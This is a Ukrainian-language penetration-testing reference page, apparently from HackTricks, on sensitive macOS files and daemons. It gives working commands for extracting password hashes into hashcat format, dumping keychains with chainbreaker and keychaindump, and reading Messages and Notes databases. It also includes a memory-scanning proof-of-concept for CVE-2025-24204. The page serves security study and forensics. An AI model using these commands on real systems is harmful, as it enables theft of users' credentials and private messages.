# <span class="translation-source-anchor" id="macos-sensitive-locations--interesting-daemons"></span>Чутливі місця macOS і цікаві демони

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="passwords"></span>Паролі

### <span class="translation-source-anchor" id="shadow-passwords"></span>Тіньові паролі

Тіньовий пароль зберігається разом із конфігурацією користувача у файлах plist, розташованих у **`/var/db/dslocal/nodes/Default/users/`**.\
За допомогою такого однорядкового скрипту можна отримати **всю інформацію про користувачів** (включно з даними хешів):

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

[**Скрипти на кшталт цього**](https://gist.github.com/teddziuba/3ff08bdda120d1f7822f3baf52e606c2) або [**цього**](https://github.com/octomagon/davegrohl.git) можна використовувати для перетворення хешу у **формат** **hashcat**.

Альтернативний однорядковий скрипт, який отримає облікові дані всіх облікових записів, що не є службовими, у форматі hashcat `-m 7100` (macOS PBKDF2-SHA512):

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

Ще один спосіб отримати `ShadowHashData` користувача — скористатися `dscl`: `` sudo dscl . -read /Users/`whoami` ShadowHashData ``

#### <span class="translation-source-anchor" id="convert-copied-shadowhashdata-on-linux"></span>Перетворення скопійованого ShadowHashData у Linux

Якщо атрибут скопіювали на хост для злому в Linux, збережіть у `shadowhash.hex` **лише його шістнадцяткові байти** (без мітки `ShadowHashData:`). В Ubuntu утиліта `libplist-utils` перетворює декодований двійковий plist на читабельний XML без `plutil` із macOS.<sup>[[5]](#references)</sup>

```bash
sudo apt install libplist-utils
xxd -r -p shadowhash.hex > shadowhash.bplist
plistutil -i shadowhash.bplist -o shadowhash.xml -f xml1
```

У XML використовуйте `iterations`, а також закодовані в base64 значення `salt` і `entropy` з **`SALTED-SHA512-PBKDF2`**, а не окремий верифікатор SRP. Задайте для `salt_b64` і `entropy_b64` відповідний вміст XML `<data>`. Декодуйте їх у hex і сформуйте один рядок у форматі `$ml$<iterations>$<salt_hex>$<entropy_hex>` для режиму Hashcat `7100`. Це офлайновий підбір після отримання хешу з привілейованим доступом, а не спосіб початкового доступу чи підвищення привілеїв.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
printf '%s' "$salt_b64" | base64 -d | xxd -p -c 2000
printf '%s' "$entropy_b64" | base64 -d | xxd -p -c 2000
```

### /etc/master.passwd

Цей файл **використовується лише** , коли система запускається у **однокористувацькому режимі** (тож це трапляється нечасто).

### <span class="translation-source-anchor" id="keychain-dump"></span>Дамп зв’язки ключів

Зверніть увагу: під час використання бінарного файла security для **отримання дампу розшифрованих паролів** користувачеві буде запропоновано кілька разів дозволити цю операцію.

```bash
#security
security dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

У сучасних версіях macOS найцікавішими сховищами зазвичай є **`~/Library/Keychains/login.keychain-db`** і **`/Library/Keychains/System.keychain`**. Це файли на основі SQLite, але доступ до відкритого тексту й надалі надає посередник **`securityd`**: викрадення необробленої бази даних здебільшого дає лише метадані та зашифровані блоки, якщо не отримати також пароль користувача, `SystemKey` або головний ключ із пам’яті.<sup>[[2]](#references)</sup>

### [Keychaindump](https://github.com/juuso/keychaindump)

> [!CAUTION]
> З огляду на цей коментар [juuso/keychaindump#10 (коментар)](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760), схоже, що ці інструменти більше не працюють у Big Sur.

### <span class="translation-source-anchor" id="keychaindump-overview"></span>Огляд Keychaindump

Було розроблено інструмент **keychaindump** для вилучення паролів зі зв’язок ключів macOS, однак у новіших версіях macOS, як-от Big Sur, він має обмеження, про що свідчить [обговорення](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760). Щоб скористатися **keychaindump** , зловмиснику потрібно отримати доступ і підвищити привілеї до рівня **root**. Інструмент використовує той факт, що для зручності зв’язка ключів за замовчуванням розблоковується під час входу користувача в систему, що дає програмам змогу отримувати до неї доступ без повторного введення пароля користувача. Однак якщо користувач вирішить блокувати зв’язку ключів після кожного використання, **keychaindump** стане неефективним.

**Keychaindump** працює, націлюючись на певний процес під назвою **securityd**, який Apple описує як демон для операцій авторизації та криптографії, необхідний для доступу до зв’язки ключів. Процес вилучення передбачає пошук **головного ключа** , отриманого з пароля користувача для входу в систему. Цей ключ необхідний для читання файла зв’язки ключів. Щоб знайти **головний ключ**, **keychaindump** сканує купу пам’яті **securityd** за допомогою команди `vmmap`, шукаючи можливі ключі в ділянках із позначкою `MALLOC_TINY`. Для перевірки цих ділянок пам’яті використовується така команда:

```bash
sudo vmmap <securityd PID> | grep MALLOC_TINY
```

Виявивши можливі головні ключі, **keychaindump** шукає в купах певний шаблон (`0x0000000000000018`), який вказує на можливий головний ключ. Щоб скористатися цим ключем, потрібні додаткові кроки, зокрема деобфускація, як описано у вихідному коді **keychaindump**. Аналітикам, які досліджують цю тему, слід зауважити, що критично важливі дані для розшифрування зв’язки ключів зберігаються в пам’яті процесу **securityd** . Приклад команди для запуску **keychaindump** :

```bash
sudo ./keychaindump
```

### <span class="translation-source-anchor" id="chainbreaker"></span>злам ланцюжка

[**Chainbreaker**](https://github.com/n0fate/chainbreaker) може у спосіб, що відповідає криміналістичним вимогам, вилучати зв’язки ключів macOS такі типи інформації:

- Хешований пароль зв’язки ключів, придатний для зламування за допомогою [hashcat](https://hashcat.net/hashcat/) або [John the Ripper](https://www.openwall.com/john/)
- Паролі для інтернету
- Загальні паролі
- Приватні ключі
- Відкриті ключі
- Сертифікати X509
- Захищені нотатки
- Паролі Appleshare

Якщо відомий пароль для розблокування зв’язки ключів, є головний ключ, отриманий за допомогою [volafox](https://github.com/n0fate/volafox) або [volatility](https://github.com/volatilityfoundation/volatility), чи є файл розблокування, наприклад SystemKey, Chainbreaker також надасть паролі у відкритому вигляді.

Якщо розблокувати зв’язку ключів жодним із цих способів не вдається, Chainbreaker покаже всю іншу доступну інформацію.

#### <span class="translation-source-anchor" id="dump-keychain-keys"></span>**Вивантажити ключі зв’язки ключів**

```bash
#Dump all keys of the keychain (without the passwords)
python2.7 chainbreaker.py --dump-all /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-systemkey"></span>**Вивантажити ключі зв’язки ключів (із паролями) за допомогою SystemKey**

```bash
# First, get the keychain decryption key
# To get this decryption key you need to be root and SIP must be disabled
hexdump -s 8 -n 24 -e '1/1 "%.2x"' /var/db/SystemKey && echo
## Use the previous key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-cracking-the-hash"></span>**Вивантажити ключі зв’язки ключів (із паролями), зламавши хеш**

```bash
# Get the keychain hash
python2.7 chainbreaker.py --dump-keychain-password-hash /Library/Keychains/System.keychain
# Crack it with hashcat
hashcat.exe -m 23100 --keep-guessing hashes.txt dictionary.txt
# Use the key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-memory-dump"></span>**Вивантаження ключів зв’язки ключів (із паролями) за допомогою дампа пам’яті**

[Виконайте ці кроки](../index.html#dumping-memory-with-osxpmem), щоб створити **дамп пам’яті**

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unfortunately, Volafox does not support recent macOS versions
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-using-users-password"></span>**Вивантаження ключів зв’язки ключів (із паролями) за допомогою пароля користувача**

Якщо ви знаєте пароль користувача, його можна використати, щоб **вивантажити й розшифрувати зв’язки ключів, що належать цьому користувачеві**.

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users/<username>/Library/Keychains/login.keychain-db
```

### <span class="translation-source-anchor" id="keychain-master-key-via-gcore-entitlement-cve-2025-24204"></span>Головний ключ зв’язки ключів через entitlement `gcore` (CVE-2025-24204)

У macOS 15.0 (Sequoia) постачався `/usr/bin/gcore` з entitlement **`com.apple.system-task-ports.read`** , тож будь-який локальний адміністратор (або шкідливий підписаний застосунок) міг зняти дамп **пам’яті будь-якого процесу, навіть за ввімкненого SIP/TCC**. Дамп `securityd` розкриває **головний ключ зв’язки ключів** у відкритому вигляді й дає змогу розшифрувати `login.keychain-db` без пароля користувача.<sup>[[1]](#references)</sup>

**Швидка перевірка на вразливих збірках (15.0–15.2):**

```bash
sudo pgrep securityd        # usually a single PID
sudo gcore -o /tmp/securityd $(pgrep securityd)   # produces /tmp/securityd.<pid>
python3 - <<'PY'
import mmap,re,sys
with open('/tmp/securityd.'+sys.argv[1],'rb') as f:
    mm=mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ)
    for m in re.finditer(b'\x00\x00\x00\x00\x00\x00\x00\x18.{96}',mm):
        c=m.group(0)
        if b'SALTED-SHA512-PBKDF2' in c: print(c.hex()); break
PY $(pgrep securityd)
```
Передайте витягнутий ключ у шістнадцятковому форматі Chainbreaker (`--key <hex>`) для розшифрування зв’язки ключів входу. Apple видалила entitlement у **macOS 15.3+**, тож це працює лише на непатчених збірках Sequoia або системах, де залишився вразливий бінарний файл.

### kcpassword

Файл **kcpassword** містить **пароль користувача для входу**, але лише якщо власник системи **увімкнув автоматичний вхід**. У такому разі користувач входитиме в систему автоматично, без запиту пароля (що не надто безпечно).

Пароль зберігається у файлі **`/etc/kcpassword`** у вигляді XOR із ключем **`0x7D 0x89 0x52 0x23 0xD2 0xBC 0xDD 0xEA 0xA3 0xB9 0x1F`**. Якщо пароль користувача довший за ключ, ключ використовуватиметься повторно.\
Тому відновити пароль досить легко, наприклад за допомогою таких скриптів, як [**цей**](https://gist.github.com/opshope/32f65875d45215c3677d).

## <span class="translation-source-anchor" id="interesting-information-in-databases"></span>Цікава інформація в базах даних

### <span class="translation-source-anchor" id="messages"></span>Повідомлення

```bash
sqlite3 $HOME/Library/Messages/chat.db .tables
sqlite3 $HOME/Library/Messages/chat.db 'select * from message'
sqlite3 $HOME/Library/Messages/chat.db 'select * from attachment'
sqlite3 $HOME/Library/Messages/chat.db 'select * from deleted_messages'
sqlite3 $HOME/Suggestions/snippets.db 'select * from emailSnippets'
```

### <span class="translation-source-anchor" id="notifications"></span>Сповіщення

До **Sequoia** сховище Центру сповіщень зазвичай можна знайти в **`$(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db`**. У **Sequoia+** Apple перенесла його до захищеного TCC групового контейнера **`$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db`**.

Більшість цікавої інформації зберігається у стовпцях **blob** , тому потрібно витягти цей вміст і перетворити його на читабельний для людини формат (`plutil -p -`, `strings` або невеликий парсер). Приклади швидкого аналізу:

```bash
# Legacy location (older releases / affected builds)
DA=$(getconf DARWIN_USER_DIR)
strings "$DA/com.apple.notificationcenter/db2/db" | grep -i -A4 slack
sqlite3 "$DA/com.apple.notificationcenter/db2/db"   "select hex(data) from record order by delivered_date desc limit 1;" | xxd -r -p - | plutil -p -

# Sequoia+ location (TCC-protected)
sqlite3 "$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db"   "select app_identifier, presented, datetime(delivered_date+978307200,'unixepoch'), hex(data) from record order by delivered_date desc limit 5;"
```

#### <span class="translation-source-anchor" id="recent-privacy-issues-notificationcenter-db"></span>Нещодавні проблеми з конфіденційністю (БД NotificationCenter)

- У macOS **14.7–15.1** Apple зберігала вміст банерів у базі SQLite `db2/db` без належного приховування. CVE **CVE-2024-44292/44293/40838/54504** давали будь-якому локальному користувачеві змогу читати текст сповіщень інших користувачів, просто відкривши базу даних (без запиту TCC).<sup>[[3]](#references)</sup>
- Apple усунула цю проблему, перенісши БД до `group.com.apple.usernoted` і захистивши її за допомогою TCC у новіших збірках Sequoia. Тому в актуальних системах для її читання зазвичай потрібен відповідний контекст користувача або обхід TCC.<sup>[[4]](#references)</sup>
- На застарілих кінцевих пристроях перед оновленням або перезавантаженням скопіюйте файли `db`, `db-wal` і `db-shm` разом, якщо хочете зберегти артефакти.

### <span class="translation-source-anchor" id="notes"></span>Примітки

**Нотатки** користувачів можна знайти в `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

# ZICNOTEDATA.ZDATA is usually a gzip-compressed protobuf blob
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.z ; done
```

Якщо наведений вище однорядковий вивід надто захаращений, експортуйте `ZICNOTEDATA.ZDATA`, розпакуйте його за допомогою gunzip і розберіть protobuf: зазвичай це надійніше, ніж запускати `strings` безпосередньо для SQLite.

### <span class="translation-source-anchor" id="background-tasks--login-items"></span>Фонові завдання / елементи входу

Починаючи з **Ventura**, елементи входу, схвалені користувачем, і деякі фонові завдання відстежуються у сховищах **BTM** , таких як **`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`** та версійований системний кеш **`/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v<xx>.btm`**.

Ці файли корисні для швидкого виявлення механізмів закріплення, допоміжних інструментів і деяких фонових елементів, якими керує MDM:

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm | head -100
sfltool dumpbtm
```

Щоб дізнатися більше про закріплення та внутрішню будову BTM, перегляньте [сторінку про місця автозапуску](../../macos-auto-start-locations.md#login-items) і [нотатки про керування фоновими завданнями](../macos-security-protections/README.md#background-tasks-management).

## <span class="translation-source-anchor" id="preferences"></span>Параметри

У macOS налаштування програм зберігаються в **`$HOME/Library/Preferences`** , а в iOS — у `/var/mobile/Containers/Data/Application/<UUID>/Library/Preferences`.

У macOS інструмент командного рядка **`defaults`** можна використовувати, щоб **змінювати файл налаштувань**.

**`/usr/sbin/cfprefsd`** надає служби XPC `com.apple.cfprefsd.daemon` і `com.apple.cfprefsd.agent`; його можна викликати для виконання таких дій, як зміна налаштувань.

## <span class="translation-source-anchor" id="opendirectory-permissionsplist"></span>permissions.plist OpenDirectory

Файл `/System/Library/OpenDirectory/permissions.plist` містить дозволи, застосовані до атрибутів вузлів, і захищений SIP.\
Цей файл надає певним користувачам дозволи за UUID (а не за uid), щоб вони могли отримувати доступ до певної конфіденційної інформації, зокрема `ShadowHashData`, `HeimdalSRPKey` і `KerberosKeys`:

```xml
[...]
<key>dsRecTypeStandard:Computers</key>
<dict>
	<key>dsAttrTypeNative:ShadowHashData</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
	<key>dsAttrTypeNative:KerberosKeys</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
[...]
```

## <span class="translation-source-anchor" id="system-notifications"></span>Системні сповіщення

### <span class="translation-source-anchor" id="darwin-notifications"></span>Сповіщення Darwin

Основна служба сповіщень — **`/usr/sbin/notifyd`**. Щоб отримувати сповіщення, клієнти мають зареєструватися через Mach-порт `com.apple.system.notification_center` (перевірити їх можна за допомогою `sudo lsmp -p <pid notifyd>`). Налаштувати службу можна через файл `/etc/notify.conf`.

Назви сповіщень — це унікальні позначення у форматі зворотного DNS, і коли надсилається сповіщення з однією з таких назв, його отримують клієнти, які вказали, що можуть його обробляти.

Поточний стан (і всі назви) можна вивести, надіславши процесу notifyd сигнал SIGUSR2 і прочитавши створений файл: `/var/run/notifyd_<pid>.status`:

```bash
ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]
```

### <span class="translation-source-anchor" id="distributed-notification-center"></span>Центр розподілених сповіщень

**Центр розподілених сповіщень** , основним виконуваним файлом якого є **`/usr/sbin/distnoted`**, — це ще один спосіб надсилання сповіщень. Він надає деякі служби XPC і виконує певні перевірки, намагаючись перевірити клієнтів.

### <span class="translation-source-anchor" id="apple-push-notifications-apn"></span>Служба push-сповіщень Apple (APN)

У цьому разі програми можуть реєструватися для отримання **топіків**. Клієнт створює токен, зв’язуючись із серверами Apple через **`apsd`**.\
Тоді провайдери також згенерують токен і зможуть підключитися до серверів Apple, щоб надсилати повідомлення клієнтам. Ці повідомлення локально отримує **`apsd`** , який передає сповіщення застосунку, що очікує на нього.

Налаштування розташовані в `/Library/Preferences/com.apple.apsd.plist`.

У macOS локальна база даних повідомлень розташована в `/Library/Application\ Support/ApplePushService/aps.db`, а в iOS — у `/var/mobile/Library/ApplePushService`. Вона містить 3 таблиці: `incoming_messages`, `outgoing_messages` і `channel`.

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

Також можна отримати інформацію про демон і підключення за допомогою:

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## <span class="translation-source-anchor" id="user-notifications"></span>Сповіщення користувача

Це сповіщення, які користувач має бачити на екрані:

- **`CFUserNotification`**: цей API дає змогу показати на екрані спливне вікно з повідомленням.
- **Дошка оголошень**: в iOS вона показує банер, який зникає, а потім зберігається в Центрі сповіщень.
- **`NSUserNotificationCenter`**: застаріла служба Центру сповіщень у macOS. У старіших версіях база даних зазвичай міститься в `/var/folders/<user temp>/0/com.apple.notificationcenter/db2/db`; у Sequoia та новіших версіях її перенесено до `~/Library/Group Containers/group.com.apple.usernoted/db2/db`.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [HelpNetSecurity — macOS: право gcore дозволило отримати головний ключ Keychain (CVE-2025-24204)](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [2] [Безпека платформ Apple — захист даних Keychain](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [3] [Rapid7 — розкриття даних SQLite Центру сповіщень (CVE-2024-44292 та ін.)](https://www.rapid7.com/db/vulnerabilities/apple-osx-notificationcenter-cve-2024-44292/)
- [4] [9to5Mac — Apple реагує на занепокоєння щодо конфіденційності бази даних Центру сповіщень у macOS Sequoia](https://9to5mac.com/2024/09/01/security-bite-apple-addresses-privacy-concerns-around-notification-center-database-in-macos-sequoia/)
- [5] [SRA Labs — злам паролів macOS](https://labs.sra.io/posts/macospasswordcracking)
- [6] [Приклади хешів Hashcat — macOS v10.8+ (PBKDF2-SHA512)](https://hashcat.net/wiki/doku.php?id=example_hashes)

{{#include ../../../banners/hacktricks-training.md}}
